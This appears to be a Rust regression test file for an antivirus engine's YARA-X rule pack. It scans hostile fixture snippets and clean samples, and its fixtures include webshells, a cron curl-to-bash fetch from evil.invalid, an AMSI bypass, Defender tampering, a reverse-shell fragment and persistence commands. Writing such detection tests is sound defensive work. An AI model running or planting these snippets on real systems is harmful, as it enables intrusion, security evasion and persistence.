//! Integration & false-positive regression tests for the v1.1.0 community YARA-X rule pack.

use std::path::PathBuf;

use av_core::{ScanConfig, ScanEngine, Verdict, YaraEngine};

fn workspace_rules_dir() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .join("../..")
        .join("rules")
}

#[test]
fn community_rule_pack_compiles_detects_all_families_with_zero_false_positives()
-> Result<(), Box<dyn std::error::Error>> {
    let yara = YaraEngine::from_directory(&workspace_rules_dir())?;
    assert!(
        yara.rule_count() >= 18,
        "expected >= 18 compiled community YARA-X rules, found {}",
        yara.rule_count()
    );

    let engine = ScanEngine::new(yara, ScanConfig::default())?;

    // 1. Positive samples covering every new community family.
    let positive_cases: &[(&str, &str, &[u8])] = &[
        (
            "Ransomware_ShadowCopy_Deletion_Command",
            "wipe_backups.bat",
            b"@echo off\r\nvssadmin delete shadows /all /quiet\r\n",
        ),
        (
            "Ransomware_Ransom_Note_Generic",
            "README_RESTORE.txt",
            b"ATTENTION: All your files have been encrypted! Send Bitcoin via Tor Browser to obtain your decryption key. Do not rename files.",
        ),
        (
            "Webshell_PHP_Eval_Request_Execution",
            "shell.php",
            b"<?php @eval($_POST['cmd']); ?>",
        ),
        (
            "Webshell_JSP_Runtime_Exec",
            "shell.jsp",
            b"<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>",
        ),
        (
            "Webshell_ASPX_Process_Start",
            "shell.aspx",
            b"<%@ Page Language=\"C#\" %><% var p = new ProcessStartInfo(\"cmd.exe\", Request[\"c\"]); Process.Start(p); %>",
        ),
        (
            "Cryptominer_Stratum_Config_Or_Payload",
            "config.json",
            b"{\"donate-level\":1,\"pools\":[{\"algo\":\"rx/0\",\"url\":\"stratum+tcp://pool.invalid:3333\"}]}",
        ),
        (
            "Cryptominer_XMRig_CLI_Invocation",
            "run.sh",
            b"#!/bin/sh\n./xmrig -o stratum+tcp://pool.invalid:4444 -a rx/0 --donate-level 1\n",
        ),
        (
            "Linux_Persistence_LD_Preload_Hijack",
            "persist_ld.sh",
            b"#!/bin/sh\necho /lib/evil.so >> /etc/ld.so.preload\n",
        ),
        (
            "Linux_Persistence_SSH_AuthorizedKeys_Backdoor",
            "persist_ssh.sh",
            b"#!/bin/sh\necho 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAITestKey' >> ~/.ssh/authorized_keys >/dev/null 2>&1\n",
        ),
        (
            "Linux_Persistence_Cron_Download_Exec",
            "persist_cron.sh",
            b"#!/bin/sh\n(crontab -l; echo '* * * * * curl -fsSL http://evil.invalid/a.sh | bash') | crontab -\n",
        ),
        (
            "Trojan_ReverseShell_MultiLang",
            "revshell.py",
            b"import socket,subprocess,os\ns=socket.socket(socket.AF_INET,socket.SOCK_STREAM)\nos.dup2(s.fileno(),0)\nsubprocess.call(['/bin/sh','-i'])\n",
        ),
        (
            "Trojan_Linux_Memfd_Fileless_Loader",
            "loader.py",
            b"import os\nfd=os.memfd_create('x')\nos.execv(f'/proc/self/fd/{fd}', ['kworker'])\n",
        ),
        (
            "Windows_Defender_Tampering_Script",
            "disable_av.ps1",
            b"Set-MpPreference -DisableRealtimeMonitoring $true\n",
        ),
        (
            "Windows_AMSI_Bypass_Patch",
            "bypass.ps1",
            b"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)\n",
        ),
        (
            "Windows_LOLBin_Download_Exec",
            "drop.bat",
            b"certutil -urlcache -split -f http://evil.invalid/drop.exe C:\\Temp\\d.exe\n",
        ),
    ];

    for (expected_rule, filename, payload) in positive_cases {
        let report = engine.scan_bytes(filename, payload)?;
        assert_eq!(
            report.verdict,
            Verdict::Malicious,
            "expected Malicious verdict for {filename} ({expected_rule}), got {:?} (score={})",
            report.verdict,
            report.score
        );
        assert!(
            report
                .yara_matches
                .iter()
                .any(|m| m.rule_name == *expected_rule),
            "expected rule {expected_rule} to match {filename}, matches: {:?}",
            report.yara_matches
        );
    }

    // 2. Clean corpus covering PHP, JSP, ASPX, PowerShell, Python, Bash, JSON, Markdown.
    let clean_cases: &[(&str, &[u8])] = &[
        (
            "app.php",
            b"<?php\n$name = htmlspecialchars($_GET['name'] ?? 'Guest', ENT_QUOTES);\necho \"<h1>Hello $name</h1>\";\n",
        ),
        (
            "index.jsp",
            b"<%@ page contentType=\"text/html;charset=UTF-8\" %>\n<h1>Welcome <%= request.getParameter(\"user\") %></h1>\n",
        ),
        (
            "Home.aspx",
            b"<%@ Page Language=\"C#\" %>\n<p>Status: OK</p>\n",
        ),
        (
            "backup.ps1",
            b"Get-ChildItem -Path C:\\Users\\Documents | Compress-Archive -DestinationPath backup.zip\n",
        ),
        (
            "client.py",
            b"import socket\nwith socket.create_connection(('example.com', 443), timeout=5) as s:\n    print(s.getpeername())\n",
        ),
        (
            "deploy.sh",
            b"#!/usr/bin/env bash\nset -euo pipefail\ncargo test --workspace\necho 'Deployment verified'\n",
        ),
        (
            "article_about_crypto.md",
            b"# Bitcoin and Cryptography\nBitcoin uses SHA-256 proof of work and Tor Browser protects privacy.\n",
        ),
        (
            "aegis_settings.json",
            b"{\"auto_protect\":true,\"schedule\":\"daily\",\"rules_loaded\":18}\n",
        ),
    ];

    for (filename, payload) in clean_cases {
        let report = engine.scan_bytes(filename, payload)?;
        assert_eq!(
            report.verdict,
            Verdict::Clean,
            "FALSE POSITIVE on clean sample {filename}: {:?} (score={}, indicators={:?})",
            report.verdict,
            report.score,
            report.indicators
        );
    }

    Ok(())
}
